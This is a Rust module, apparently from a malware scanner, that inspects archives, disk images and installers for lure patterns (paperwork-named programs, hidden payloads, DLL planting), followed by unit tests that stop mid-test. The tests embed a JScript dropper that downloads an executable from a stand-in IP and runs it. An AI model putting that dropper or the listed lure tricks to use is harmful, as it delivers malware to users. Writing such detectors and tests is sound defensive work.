//! Archives, disk images and installers: zip, RAR, 7z, cabinet, tar, gzip, ISO and MSI. Each entry is scanned like a
//! file of its own, archives inside archives included, then the entries are looked at together: what
//! makes a lure is often not one file but how they sit side by side (a signed program under a new
//! name next to a planted library, a shortcut beside a hidden program).
//!
//! Entries are unpacked one at a time, so memory stays at the size of the largest one. Each container
//! has a byte budget, and one file with everything nested in it shares a byte budget and an entry
//! budget (`extract::with_shared_budget`), so a crafted archive costs a bounded amount of work.

use crate::extract::{self, Kind};
use crate::pe::{self, Pe};
use crate::rules::{Pack, Severity};
use crate::{cabinet, heur, iso, msi, rar, reputation, scanner, sevenz, tar, Finding};
use std::collections::HashMap;

/// How deep archives inside archives are opened.
pub(crate) const MAX_DEPTH: usize = 4;
/// Most entries looked at in one archive.
const MAX_ENTRIES: usize = 2_000;
/// Most bytes of one entry of a packed archive, and of an image or a stored one (the quick scan's cap).
const PACKED_CAP: usize = 64 * 1024 * 1024;
const STORED_CAP: usize = scanner::MAX_FILE as usize;

/// Archives, and the internet shortcuts that point at one.
const ARCHIVE_EXT: &[&str] = &["zip", "rar", "7z", "cab", "tar", "gz", "tgz", "url"];
/// Files that open in a viewer or not at all.
const INERT_EXT: &[&str] = &["png", "jpg", "jpeg", "gif", "bmp", "webp", "ico", "svg", "ttf", "otf", "woff", "woff2", "mp3", "wav", "mp4", "mov", "avi", "mkv", "class", "css", "map"];
/// Extensions that run code: an encrypted archive holding one cannot be checked and is a common trick.
const PROGRAM_EXT: &[&str] = &["exe", "scr", "com", "pif", "cpl", "dll", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "bat", "cmd", "lnk", "msi", "jar", "iso", "img"];
/// Program and script extensions a lure dresses up: the double-click runs them.
const RUNS_ON_CLICK: &[&str] = &["exe", "scr", "com", "pif", "cpl", "js", "jse", "vbs", "vbe", "wsf", "hta", "bat", "cmd", "ps1", "msi", "jar"];
/// Scripts and shortcuts: a disk image that holds only one of these exists to run it.
const SCRIPT_OR_SHORTCUT: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "hta", "bat", "cmd", "ps1", "lnk", "scr", "pif", "com"];
/// The same for an archive whose entry cannot be read. Batch and PowerShell files are left out:
/// colleagues do send each other one of those in an archive.
const LONE_IN_ARCHIVE: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "hta", "lnk", "scr", "pif", "com"];
/// Words of the paperwork mail lures pretend to be (English and Vietnamese, with and without marks).
/// Not here: words that real programs carry (scan, document, transfer, bank).
const LURE_WORDS: &[&str] = &[
    "invoice", "purchase order", "payment", "remittance", "quotation", "rfq", "shipping", "shipment", "dhl",
    "fedex", "waybill", "awb", "statement", "contract", "receipt", "hoa don", "hoadon", "hóa đơn", "hoá đơn",
    "bao gia", "baogia", "báo giá", "hop dong", "hopdong", "hợp đồng", "thanh toan", "thanhtoan", "thanh toán",
    "chuyen khoan", "chuyển khoản", "don hang", "đơn hàng", "giao hang", "giao hàng", "cong van", "công văn",
    "thong bao", "thông báo", "quyet dinh", "quyết định",
];
/// Words of a program that really is one: invoicing and shipping software names itself after its job.
const SOFTWARE_WORDS: &[&str] = &["setup", "install", "installer", "update", "portable", "x64", "x86", "win32", "win64", "driver", "viewer", "manager", "client", "plugin", "tool"];
/// Windows' own libraries that programs load by name. Windows looks in the program's folder first,
/// so a planted copy runs inside a program the user trusts. Microsoft's own copies are signed.
const SYSTEM_DLLS: &[&str] = &[
    "version.dll", "msi.dll", "credui.dll", "cabinet.dll", "cryptsp.dll", "cryptbase.dll", "userenv.dll", "wtsapi32.dll",
    "uxtheme.dll", "winmm.dll", "dwmapi.dll", "propsys.dll", "netapi32.dll", "secur32.dll", "sspicli.dll", "profapi.dll",
    "iphlpapi.dll", "mpr.dll", "textshaping.dll", "wininet.dll", "winhttp.dll", "urlmon.dll", "bcrypt.dll", "oleacc.dll",
    "wsock32.dll", "dnsapi.dll", "linkinfo.dll", "ntshrui.dll", "srvcli.dll", "edputil.dll", "msimg32.dll", "wevtapi.dll",
];
/// Names engines give the program every application built on them ships renamed.
const ENGINE_NAMES: &[&str] = &["electron", "nw", "java", "javaw", "python", "pythonw", "autohotkey", "nwjs", "cefclient", "unityplayer"];

fn ext_of(name: &str) -> String {
    name.rsplit_once('.').map(|(_, x)| x.trim().to_ascii_lowercase()).unwrap_or_default()
}

fn base_of(path: &str) -> &str {
    path.rsplit(['/', '\\']).next().unwrap_or(path)
}

fn folder_of(path: &str) -> &str {
    path.rsplit_once('/').map_or("", |(d, _)| d)
}

/// A program named like paperwork: "Hoa don thang 11.exe", "DHL_AWB_7731.scr". Not "HoaDon-Setup.exe".
pub(crate) fn lure_program(name: &str) -> bool {
    let base = base_of(name).to_lowercase();
    let ext = ext_of(&base);
    let stem = base.rsplit_once('.').map_or(base.as_str(), |(s, _)| s);
    let split: String = stem.chars().map(|c| if c.is_alphanumeric() { c } else { ' ' }).collect();
    let words: Vec<&str> = split.split_whitespace().collect();
    let text = format!(" {} ", words.join(" "));
    RUNS_ON_CLICK.contains(&ext.as_str())
        && !words.iter().any(|w| SOFTWARE_WORDS.contains(w) || w.ends_with("setup"))
        && LURE_WORDS.iter().any(|w| text.contains(&format!(" {w} ")))
}

fn finding(rule: String, vi: String, en: String) -> Finding {
    Finding { rule, family: "archive".into(), severity: Severity::Suspicious, message_vi: vi, message_en: Some(en), auto_quarantine: false }
}

/// What an archive says about one file before it is unpacked.
struct Entry {
    path: String,
    size: u64,
    encrypted: bool,
    hidden: bool,
}

/// What the scan of the whole file carries along.
#[derive(Clone, Copy)]
pub(crate) struct Scan<'a> {
    pub pack: Option<&'a Pack>,
    pub reputation: Option<&'a reputation::Reputation>,
    /// Archives around this one.
    pub depth: usize,
}

struct Reader<'a> {
    label: &'static str,
    scan: Scan<'a>,
    entries: Vec<Entry>,
    programs: Vec<(usize, Pe)>,
    /// Something inside was not looked at: too large, too many, too deep, damaged or locked away.
    partly: bool,
    out: Vec<Finding>,
}

/// Which archive `b` is, if it is one this module opens.
fn label(b: &[u8]) -> Option<&'static str> {
    if extract::kind(b) == Kind::Zip {
        Some("zip")
    } else if rar::is_rar(b) {
        Some("rar")
    } else if sevenz::is_7z(b) {
        Some("7z")
    } else if extract::kind(b) == Kind::Ole {
        // Settled when it is opened: other OLE2 files are documents.
        Some("msi")
    } else if cabinet::is_cab(b) {
        Some("cab")
    } else if tar::is_gzip(b) {
        Some("gz")
    } else if iso::is_iso(b) {
        Some("iso")
    } else if tar::is_tar(b) {
        Some("tar")
    } else {
        None
    }
}

/// An archive or disk image that holds other people's files. Office files and installers are zip and
/// OLE2 inside too, but each is one thing.
pub(crate) fn is_container(b: &[u8]) -> bool {
    label(b).is_some_and(|l| l != "msi" && !(l == "zip" && extract::is_office_package(b)))
}

/// Findings of everything inside an archive or disk image, as `<rule>@<label>` with the entry's
/// name. Nothing when `b` is no archive or lies too deep.
pub(crate) fn findings(name: &str, b: &[u8], scan: Scan<'_>) -> Vec<Finding> {
    let Some(label) = label(b) else { return Vec::new() };
    if scan.depth >= MAX_DEPTH {
        return if label == "msi" && msi::open(b).is_none() { Vec::new() } else { vec![partly(label)] };
    }
    let mut r = Reader { label, scan, entries: Vec::new(), programs: Vec::new(), partly: false, out: Vec::new() };
    let budget = extract::ZIP_BUDGET as usize;
    match label {
        "zip" => {
            let mut z = match extract::ZipReader::open(b, MAX_ENTRIES) {
                Ok(z) => z,
                Err(e) => {
                // A half-finished download, or a backup of more files than are looked at: said, not
                // accused. Entries laid over one another, or a program listed twice, are what makes
                // two readers see different files, and no zip tool writes them.
                let names = extract::zip_names_anyway(b);
                let runs = |n: &&String| ext_of(n) != "jar" && RUNS_ON_CLICK.contains(&ext_of(n).as_str());
                let mut seen = std::collections::HashSet::new();
                let twice = names.iter().filter(runs).find(|n| !seen.insert(n.as_str()));
                let program = twice.or_else(|| if format!("{e:#}").contains("overlap") { names.iter().find(runs) } else { None });
                if let Some(n) = program.filter(|_| names.len() < 5_000) {
                    let name = base_of(n);
                    return vec![finding(
                        "builtin.zip_unreadable_program".into(),
                        format!("Tệp nén này được sắp đặt để không kiểm tra được, và bên trong có thứ chạy được ({name})."),
                        format!("The archive is built so that it cannot be checked, and it holds something that runs ({name})."),
                    )];
                }
                return vec![Finding {
                    severity: Severity::Info,
                    ..finding(
                        "builtin.zip_unreadable".into(),
                        "Genra không đọc được hết tệp nén này (hỏng hoặc quá nhiều tệp bên trong) nên chưa kiểm tra được mọi thứ.".into(),
                        "Genra could not read all of this archive (damaged, or too many files inside), so not everything in it was checked.".into(),
                    )
                }];
                }
            };
            r.entries = z.entries.iter().map(|e| Entry { path: e.name.clone(), size: e.size, encrypted: e.encrypted, hidden: e.hidden }).collect();
            r.partly = z.total() > MAX_ENTRIES;
            // An Office file's own parts are read by the Office checks. What does not belong in one is
            // looked at here: any zip with a file named [Content_Types].xml passes for one.
            let office = extract::is_office_package(b);
            for i in 0..r.entries.len() {
                let ext = ext_of(&r.entries[i].path);
                if office && !PROGRAM_EXT.contains(&ext.as_str()) && !ARCHIVE_EXT.contains(&ext.as_str()) {
                    continue;
                }
                // Too large to unpack, and next to nothing when packed: padding, like large.rs finds.
                let (size, packed) = (z.entries[i].size, z.entries[i].packed);
                if size > PACKED_CAP as u64 && packed < size / 10 && ["exe", "scr", "com", "dll", "pif", "cpl"].contains(&ext.as_str()) && !r.entries[i].encrypted {
                    let f = crate::programs::padded();
                    let name = base_of(&r.entries[i].path);
                    r.out.push(Finding { rule: format!("{}@zip", f.rule), message_vi: format!("Trong tệp nén có {name}: {}", f.message_vi), message_en: f.message_en.map(|m| format!("Inside the archive, {name}: {m}")), ..f });
                    continue;
                }
                // Pictures and compiled Java are most of the bytes in ordinary archives and run
                // nothing: a look at their first bytes is enough, unless those say otherwise.
                let inert = INERT_EXT.contains(&ext_of(&r.entries[i].path).as_str()) && !r.entries[i].encrypted;
                if inert && !z.starts_active(i) {
                    continue;
                }
                let data = z.read(i, PACKED_CAP as u64);
                if !r.entry(i, data.as_deref()) {
                    break;
                }
            }
        }
        "rar" => {
            let l = rar::list(b);
            if l.headers_encrypted {
                r.locked_names("RAR");
            }
            let files: Vec<_> = l.entries.into_iter().filter(|e| !e.dir).collect();
            r.entries = files.iter().map(|e| Entry { path: e.name.replace('\\', "/"), size: e.size, encrypted: e.encrypted, hidden: false }).collect();
            for (i, f) in files.iter().enumerate() {
                if !r.entry(i, f.stored.filter(|&(_, n)| n <= STORED_CAP).map(|(at, n)| &b[at..at + n])) {
                    break;
                }
            }
        }
        "7z" => {
            let l = sevenz::list(b, MAX_ENTRIES);
            if l.headers_encrypted {
                r.locked_names("7z");
            }
            r.partly = l.entries.len() >= MAX_ENTRIES || (l.entries.is_empty() && !l.headers_encrypted);
            r.entries = l.entries.iter().map(|e| Entry { path: e.name.clone(), size: e.size, encrypted: e.encrypted, hidden: e.hidden }).collect();
            sevenz::read(b, &l, PACKED_CAP, budget, |i, d| r.entry(i, d));
        }
        "cab" => {
            r.cabinet(b, &HashMap::new(), budget * 2);
        }
        "msi" => {
            let Some(mut m) = msi::open(b) else { return Vec::new() };
            r.out = msi::table_findings(&mut m);
            r.partly |= m.partly;
            // One budget for all its cabinets.
            let end = extract::shared_left().saturating_sub(extract::ZIP_BUDGET);
            msi::each_carried(&mut m, |c| match c {
                msi::Carried::Cabinet(cab, names) => r.cabinet(&cab, names, extract::shared_left().saturating_sub(end) as usize) && extract::shared_left() > end,
                msi::Carried::Helper(name, data) => {
                    r.entries.push(Entry { path: name, size: data.len() as u64, encrypted: false, hidden: false });
                    r.entry(r.entries.len() - 1, Some(&data))
                }
            });
        }
        "gz" => {
            // "a.tar.gz" holds a.tar; a name inside the header wins over the file's own.
            let inner = tar::gzip_name(b).unwrap_or_else(|| {
                let stem = name.rsplit_once('.').map_or(name, |(s, _)| s);
                if ext_of(name) == "tgz" { format!("{stem}.tar") } else { stem.to_string() }
            });
            let Some((data, whole)) = tar::gunzip(b, PACKED_CAP) else { return vec![partly(label)] };
            r.partly = !whole;
            r.entries = vec![Entry { path: inner, size: data.len() as u64, encrypted: false, hidden: false }];
            r.entry(0, Some(&data));
        }
        "iso" => {
            // Files of an honest image do not overlap, so together they are no larger than it. A
            // crafted one lists the same bytes thousands of times, or puts one decoy over all the
            // others: several times its size is read, then names only.
            let mut left = b.len().saturating_mul(4);
            let (files, whole) = iso::list(b);
            r.partly = !whole;
            r.entries = files.iter().map(|e| Entry { path: e.path.clone(), size: e.size as u64, encrypted: false, hidden: e.hidden }).collect();
            for (i, e) in files.iter().enumerate() {
                let readable = e.size <= STORED_CAP && e.size <= left;
                if readable {
                    left -= e.size;
                }
                if !r.entry(i, readable.then(|| &b[e.offset..e.offset + e.size])) {
                    break;
                }
            }
        }
        _ => {
            let (files, complete) = tar::list(b);
            r.partly = !complete;
            r.entries = files.iter().map(|e| Entry { path: e.name.clone(), size: e.size as u64, encrypted: false, hidden: false }).collect();
            for (i, e) in files.iter().enumerate() {
                if !r.entry(i, Some(&b[e.offset..e.offset + e.size])) {
                    break;
                }
            }
        }
    }
    if r.out.iter().all(|f| f.severity < Severity::Suspicious) {
        r.together();
    }
    if r.partly || crate::yara::spent() {
        r.out.push(partly(label));
    }
    r.out
}

/// "Safe" must not be said of what was never opened.
fn partly(label: &str) -> Finding {
    Finding {
        severity: Severity::Info,
        ..finding(
            format!("builtin.archive_partly_checked@{label}"),
            "Genra chưa xem được hết những gì bên trong tệp nén này (quá lớn, quá nhiều, quá sâu hoặc không giải nén được).".into(),
            "Genra could not look at everything inside this archive (too large, too many files, too deep, or not possible to unpack).".into(),
        )
    }
}

impl Reader<'_> {
    fn locked_names(&mut self, format: &str) {
        // Offices lock archives this way on purpose: said, not held against the file.
        self.out.push(Finding {
            severity: Severity::Info,
            ..finding(
                format!("builtin.{}_hidden_names", self.label),
                format!("Tệp {format} khoá cả tên tệp bên trong bằng mật khẩu: không ai kiểm tra được nó chứa gì."),
                format!("The {format} archive hides even its file names behind a password: nothing inside can be checked."),
            )
        });
    }

    /// The files of a cabinet, under the names the installer gives them when it has any.
    fn cabinet(&mut self, b: &[u8], names: &HashMap<String, String>, budget: usize) -> bool {
        let mut l = cabinet::list(b);
        self.partly |= l.files.len() > MAX_ENTRIES;
        l.files.truncate(MAX_ENTRIES);
        let first = self.entries.len();
        self.entries.extend(l.files.iter().map(|f| Entry {
            path: names.get(&f.name).unwrap_or(&f.name).clone(),
            size: f.size as u64,
            encrypted: false,
            hidden: f.hidden,
        }));
        let mut more = true;
        cabinet::read(b, &l, PACKED_CAP, budget, |i, d| {
            more = self.entry(first + i, d);
            more
        });
        more
    }

    /// One entry, with its bytes when they could be read. False: the budget is spent, stop.
    fn entry(&mut self, i: usize, data: Option<&[u8]>) -> bool {
        // Past the budget nothing more can be unpacked, and "cannot be read" would be said of
        // documents that are fine.
        if extract::shared_left() == 0 || !extract::shared_entry() {
            self.partly = true;
            return false;
        }
        let label = self.label;
        let e = &self.entries[i];
        let name = base_of(&e.path).to_string();
        let ext = ext_of(&name);
        if e.encrypted {
            if PROGRAM_EXT.contains(&ext.as_str()) {
                self.out.push(finding(
                    format!("builtin.{label}_locked_program"),
                    format!("Tệp nén có mật khẩu chứa chương trình ({name}): cách hay dùng để mã độc lọt qua kiểm tra."),
                    format!("A password-protected archive holds a program ({name}): a common way to slip malware past checks."),
                ));
            }
            return true;
        }
        // What the entry's own bytes show, when they can be read.
        let mut found = Vec::new();
        if let Some(data) = data {
            let inner = crate::scan_named_at(&name, data, Scan { depth: self.scan.depth + 1, ..self.scan });
            // A nested archive that was not fully checked leaves this one not fully checked.
            self.partly |= inner.findings.iter().any(|f| f.severity == Severity::Info && f.family == "archive");
            for f in inner.findings.into_iter().filter(|f| f.severity >= Severity::Suspicious) {
                found.push(Finding {
                    rule: if f.rule.contains('@') { f.rule } else { format!("{}@{label}", f.rule) },
                    family: f.family,
                    severity: f.severity,
                    message_vi: format!("Trong tệp nén có {name}: {}", f.message_vi),
                    message_en: f.message_en.map(|m| format!("Inside the archive, {name}: {m}")),
                    auto_quarantine: f.auto_quarantine,
                });
            }
            // Kept for the look at all of them together; a lure has a handful of programs.
            if self.programs.len() < 64
                && let Some(p) = pe::parse(data)
            {
                self.programs.push((i, p));
            }
        } else {
            self.partly = true;
            for f in heur::name_findings(&name) {
                found.push(Finding { rule: format!("{}@{label}", f.rule), ..f });
            }
        }
        // Then what its name and place say, only when the bytes said nothing: one entry, one finding.
        if found.is_empty() {
            let lone = self.entries.len() == 1;
            // A program that could be read and is properly signed is not a lure by its name alone.
            let signed = self.programs.last().is_some_and(|(j, p)| *j == i && p.signed);
            // Source code is full of payment.js and invoice.js. One whose text was read and does not
            // talk to Windows is just that; and an installer names its own files as it likes.
            let code = data.is_some() && ext == "js";
            if lure_program(&name) && !signed && !code && label != "msi" {
                found.push(finding(
                    format!("builtin.archive_lure_program@{label}"),
                    format!("Trong tệp nén là một chương trình đặt tên như giấy tờ ({name}): mở nó là chạy chương trình, không phải xem tài liệu."),
                    format!("The archive holds a program named like paperwork ({name}): opening it runs a program, it shows no document."),
                ));
            } else if lone && ((label == "iso" && SCRIPT_OR_SHORTCUT.contains(&ext.as_str())) || (data.is_none() && LONE_IN_ARCHIVE.contains(&ext.as_str()))) {
                found.push(finding(
                    format!("builtin.archive_lone_script@{label}"),
                    format!("Tệp nén chỉ chứa một script hoặc lối tắt ({name}): chỉ để bấm vào là chạy."),
                    format!("The archive holds nothing but a script or shortcut ({name}): it exists to be run."),
                ));
            }
        }
        self.out.extend(found);
        true
    }

    /// What the entries say side by side, when none of them said anything alone. One finding.
    fn together(&mut self) {
        // An installer's files get their folders and attributes from its tables, not from here.
        if self.label == "msi" {
            return;
        }
        let f = self.system_folder().or_else(|| self.hidden_program()).or_else(|| self.planted_library());
        self.out.extend(f);
    }

    /// A program kept in a folder named after the ones Windows hides on every drive.
    fn system_folder(&self) -> Option<Finding> {
        let e = self.entries.iter().find(|e| {
            let program = PROGRAM_EXT.contains(&ext_of(&e.path).as_str());
            // ISO 9660 names are cut to 31 characters or fewer.
            program && folder_of(&e.path).to_ascii_lowercase().split('/').any(|d| d.starts_with("system volume info") || matches!(d, "$recycle.bin" | "recycler"))
        })?;
        let name = base_of(&e.path);
        Some(finding(
            format!("builtin.archive_system_folder@{}", self.label),
            format!("Trong tệp có chương trình ({name}) giấu trong thư mục đặt tên giống thư mục hệ thống của Windows."),
            format!("A program ({name}) is tucked into a folder named like one of Windows' own system folders."),
        ))
    }

    /// Something to double-click in sight, and what it needs hidden from view.
    fn hidden_program(&self) -> Option<Finding> {
        let shortcut = self.entries.iter().any(|e| !e.hidden && ["lnk", "url"].contains(&ext_of(&e.path).as_str()));
        let opens = shortcut || self.entries.iter().any(|e| !e.hidden && RUNS_ON_CLICK.contains(&ext_of(&e.path).as_str()));
        if !opens {
            return None;
        }
        let e = self.entries.iter().find(|e| {
            let ext = ext_of(&e.path);
            // In a disk image any sizeable hidden file counts: nothing but a lure sets the flag there.
            // Icons and pictures of the drive's own look do.
            let payload = self.label == "iso" && e.size >= 64 * 1024 && !["ico", "bmp", "png", "jpg", "jpeg", "icns", "db"].contains(&ext.as_str());
            e.hidden && (PROGRAM_EXT.contains(&ext.as_str()) || payload)
        })?;
        let name = base_of(&e.path);
        Some(finding(
            format!("builtin.archive_hidden_program@{}", self.label),
            format!("Tệp để lộ một thứ để bấm vào nhưng giấu đi tệp mà nó sẽ chạy ({name}): cách mã độc che phần chính của mình."),
            format!("There is something to click in sight while the file it runs is hidden ({name}): how malware covers its main part."),
        ))
    }

    /// A signed program that loads a library nobody signed from its own folder, where the library
    /// poses as a Windows one or the program was given a new name.
    fn planted_library(&self) -> Option<Finding> {
        let (exe, dll) = self.programs.iter().filter(|(_, p)| !p.dll && p.signed && !p.signature_altered).find_map(|(i, p)| {
            let path = &self.entries[*i].path;
            let folder = folder_of(path);
            let renamed = renamed(base_of(path), p.original_name.as_deref()) && self.entries.iter().filter(|e| folder_of(&e.path) == folder).count() <= 15;
            self.programs.iter().find_map(|(j, d)| {
                let lib = &self.entries[*j].path;
                let name = base_of(lib).to_ascii_lowercase();
                let loaded = d.dll && !d.signed && folder_of(lib) == folder && p.dlls.contains(&name);
                (loaded && (renamed || SYSTEM_DLLS.contains(&name.as_str()))).then(|| (base_of(path), base_of(lib)))
            })
        })?;
        Some(finding(
            format!("builtin.archive_planted_library@{}", self.label),
            format!("Chương trình có chữ ký thật ({exe}) đi kèm một thư viện lạ không chữ ký ({dll}) mà nó sẽ tự nạp: cách mã độc núp bóng phần mềm uy tín."),
            format!("A properly signed program ({exe}) comes with an unsigned library ({dll}) it will load: how malware hides behind trusted software."),
        ))
    }
}

/// The file is not called what its maker called it. "vlc.exe" as "Claude Pro.exe" is; "Slack.exe"
/// built on Electron, "setup (1).exe" or "7z2409-x64.exe" for "7z.exe" are not.
fn renamed(name: &str, original: Option<&str>) -> bool {
    let plain = |s: &str| -> String { s.rsplit_once('.').map_or(s, |(a, _)| a).to_lowercase().chars().filter(|c| c.is_alphanumeric()).collect() };
    let (now, then) = (plain(name), plain(original.unwrap_or_default()));
    then.len() >= 3 && !now.is_empty() && !now.contains(&then) && !then.contains(&now) && !ENGINE_NAMES.contains(&then.as_str())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::extract::tests::{vba_project_bin, zip_of};
    use crate::{scan_named, Report};
    use crate::{iso::tests::image, sevenz::tests::build as seven, tar::tests as t};

    fn rules(r: &Report) -> Vec<String> {
        r.findings.iter().filter(|f| f.severity >= Severity::Suspicious).map(|f| f.rule.clone()).collect()
    }

    fn found(name: &str, b: &[u8]) -> Vec<String> {
        rules(&scan_named(name, b, None, None))
    }

    const DROPPER: &[u8] = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://203.0.113.9/a.exe");WScript.CreateObject("WScript.Shell").Run("a.exe");"#;

    #[test]
    fn rar_entries_are_judged_by_name_when_compressed_and_scanned_when_stored() {
        // Stored entries are read and scanned like a zip's.
        let r = rar::tests::rar5(&[("hoa-don.js", DROPPER, false), ("note.txt", b"hi", false)]);
        assert_eq!(rules(&scan_named("hoa-don.rar", &r, None, None)), ["builtin.script_download_run@rar"]);
        // A program named like paperwork, and a locked one.
        let r = rar::tests::rar4(&[("DHL_AWB_7731 shipping document.exe", b"MZ", false), ("x.txt", b"a", false)]);
        assert_eq!(rules(&scan_named("dhl.rar", &r, None, None)), ["builtin.archive_lure_program@rar"]);
        let r = rar::tests::rar5(&[("Bao gia thang 12.exe", b"MZ", true)]);
        assert_eq!(rules(&scan_named("bao-gia.rar", &r, None, None)), ["builtin.rar_locked_program"]);
        // Software with an ordinary name stays clean.
        for ok in ["UniKeyNT.exe", "HoaDon-Setup.exe", "Hoa don dien tu 2.1 setup.exe", "Epson Scan 2.exe", "FileTransfer.exe", "Document Scanner.exe", "Statement Viewer.exe"] {
            let r = rar::tests::rar5(&[(ok, b"MZ", false), ("readme.txt", b"a", false)]);
            assert!(rules(&scan_named("phan-mem.rar", &r, None, None)).is_empty(), "{ok}");
        }
        // One batch file a colleague sent, and an archive locked names and all.
        let r = rar::tests::rar5(&[("sao-luu.bat", b"xcopy a b", false)]);
        assert!(rules(&scan_named("sao-luu.rar", &r, None, None)).is_empty());
        let mut locked = rar::tests::rar5(&[]);
        locked.truncate(8);
        locked.extend_from_slice(&[0, 0, 0, 0, 2, 4, 0]);
        let r = scan_named("luong.rar", &locked, None, None);
        assert_eq!((r.findings[0].rule.as_str(), r.verdict), ("builtin.rar_hidden_names", Some(Severity::Info)));
    }

    #[test]
    fn disk_images_shortcut_with_hidden_program_and_lone_scripts() {
        let lnk = heur::tests::lnk(0x08, "..\\..\\Windows\\System32\\rundll32.exe", "");
        let img = image(&[("INVOICE.LNK", &lnk, false), ("UPDATE.DLL", b"MZ", true)], &[]);
        assert_eq!(rules(&scan_named("invoice.iso", &img, None, None)), ["builtin.archive_hidden_program@iso"]);
        let img = image(&[("RUN.VBS", b"x", false)], &[]);
        // The image also has an empty DOCS folder; folders do not count as files.
        assert_eq!(rules(&scan_named("run.img", &img, None, None)), ["builtin.archive_lone_script@iso"]);
        let img = image(&[("SETUP.EXE", b"MZ", false), ("AUTORUN.INF", b"x", false)], &[("MANUAL.PDF", b"%PDF")]);
        assert!(rules(&scan_named("driver.iso", &img, None, None)).is_empty());
    }

    #[test]
    fn scripts_and_disguises_inside_a_zip_are_reported_with_the_entry() {
        let z = zip_of(&[("hoa-don/Hoa don thang 11.js", DROPPER), ("doc.txt", b"hello")]);
        let r = scan_named("hoa-don.zip", &z, None, None);
        assert_eq!(rules(&r), ["builtin.script_download_run@zip"]);
        assert!(r.findings[0].message_vi.contains("Hoa don thang 11.js"));
        let z = zip_of(&[("Bao cao.pdf.exe", b"MZ")]);
        assert_eq!(rules(&scan_named("bao-cao.zip", &z, None, None)), ["builtin.name_double_extension@zip"]);
    }

    #[test]
    fn archives_inside_archives_stop_at_the_depth_limit() {
        // Every format can hold every other one.
        let mut b = zip_of(&[("a.js", DROPPER)]);
        b = seven(&[("a.zip", &b, false)]);
        b = t::gzip(&t::build(&[("a.7z", &b)]));
        assert_eq!(found("hang.tar.gz", &b), ["builtin.script_download_run@zip"], "four levels are opened");
        let deeper = zip_of(&[("hang.tgz", &b)]);
        assert!(found("o.zip", &deeper).is_empty(), "the fifth is not");
    }

    #[test]
    fn a_picture_is_skipped_unless_it_is_none() {
        let program = crate::pe::tests::build(&[(".text", 0x6000_0020, vec![0x90; 4096])], &[("KERNEL32.dll", &["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"])], false);
        assert_eq!(found("a.zip", &zip_of(&[("anh.png", &program), ("b.txt", b"x")])), ["builtin.program_injects@zip"]);
        assert!(found("a.zip", &zip_of(&[("anh.png", b"\x89PNG....")])).is_empty());
    }

    #[test]
    fn what_was_not_opened_is_said() {
        let note = |name: &str, b: &[u8]| scan_named(name, b, None, None).findings.iter().any(|f| f.rule.starts_with("builtin.archive_partly_checked") && f.severity == Severity::Info);
        let plain: &[(&str, &[u8])] = &[("a.txt", b"hello"), ("anh.png", b"\x89PNG")];
        assert!(!note("a.zip", &zip_of(plain)) && !note("a.7z", &seven(&[("a.txt", b"x", false)])) && !note("a.tar", &t::build(plain)));
        // Too many files, a compressed RAR entry inside a zip, a damaged 7z, a cut-off tar.
        let names: Vec<String> = (0..MAX_ENTRIES + 1).map(|i| format!("{i}.txt")).collect();
        assert!(note("a.zip", &zip_of(&names.iter().map(|n| (n.as_str(), &b""[..])).collect::<Vec<_>>())));
        assert!(note("a.7z", b"7z\xbc\xaf\x27\x1c\x00\x04 damaged and cut short here"));
        assert!(note("a.tar", &t::build(plain)[..514]));
        let gz = t::gzip(&crate::pe::tests::random(4000, 2));
        assert!(note("a.gz", &gz[..3000]) && !note("a.gz", &gz));
        // An image with a second file tree this reader does not know.
        let mut img = image(&[("A.TXT", b"x", false)], &[]);
        assert!(!note("a.iso", &img));
        img[20 * 2048 + 1..20 * 2048 + 6].copy_from_slice(b"NSR02");
        assert!(note("a.iso", &img));
        // A file of a type no standard names is unpacked as a file.
        let mut tar = t::build(&[("a.js", DROPPER)]);
        tar[156] = b'9';
        tar[148..156].copy_from_slice(b"        ");
        let sum: u32 = tar[..512].iter().map(|&c| u32::from(c)).sum();
        tar[148..155].copy_from_slice(format!("{sum:06o}\0").as_bytes());
        assert_eq!(found("a.tar", &tar), ["builtin.script_download_run@tar"]);
        assert!(note("a.zip", &zip_of(&[("b.7z", b"7z\xbc\xaf\x27\x1c\x00\x04 damaged and cut short here")])), "passed up from inside");
    }

    #[test]
    fn decoys_do_not_hide_what_is_beside_them() {
        // A zip that passes for an Office file.
        assert_eq!(found("hoa-don.zip", &zip_of(&[("[Content_Types].xml", b"<Types/>"), ("Hoa don.js", DROPPER)])), ["builtin.script_download_run@zip"]);
        // A cabinet where a text file covers the same bytes as the script.
        let mut cab = cabinet::tests::build(&[("a.txt", DROPPER), ("b.js", b"x")], cab::CompressionType::MsZip);
        let second = memchr::memmem::find(&cab, b"b.js").unwrap() - 16;
        cab[second..second + 4].copy_from_slice(&(DROPPER.len() as u32).to_le_bytes());
        cab[second + 4..second + 8].copy_from_slice(&0u32.to_le_bytes());
        assert_eq!(found("a.cab", &cab), ["builtin.script_download_run@cab"]);
        // A tar whose real name is in the pax header before the file.
        let head = b"24 path=x/Hoa don 12.js\n";
        let mut tar = t::build(&[("pax", head), ("a.txt", DROPPER)]);
        tar[156] = b'x';
        tar[148..156].copy_from_slice(b"        ");
        let sum: u32 = tar[..512].iter().map(|&c| u32::from(c)).sum();
        tar[148..155].copy_from_slice(format!("{sum:06o}\0").as_bytes());
        assert_eq!(found("a.tar", &tar), ["builtin.script_download_run@tar"]);
        // Two names that differ only in case, one of them a program.
        assert_eq!(found("a.zip", &zip_of(&[("a.js", b"x"), ("A.JS", DROPPER)])), ["builtin.script_download_run@zip"]);
        let many: Vec<String> = (0..extract::MAX_ZIP_ENTRIES + 1).map(|i| format!("{i}.txt")).chain(["KeToan.exe".to_string()]).collect();
        assert!(found("sao luu.zip", &zip_of(&many.iter().map(|n| (n.as_str(), &b""[..])).collect::<Vec<_>>())).is_empty());
        let z = zip_of(&[("setup.exe", b"MZ"), ("Readme.txt", b"a"), ("README.txt", b"b")]);
        assert!(found("a.zip", &z).is_empty() && found("a.zip", &z[..z.len() - 30]).is_empty());
        assert!(found("a.jar", &zip_of(&[("a.class", b"x"), ("A.class", b"x")])).is_empty());
        assert!(found("a.zip", &zip_of(&[("lib.jar", &zip_of(&[("a.class", b"x"), ("A.class", b"x")]))])).is_empty());
    }

    #[test]
    fn a_backup_is_not_moved_for_one_bad_file() {
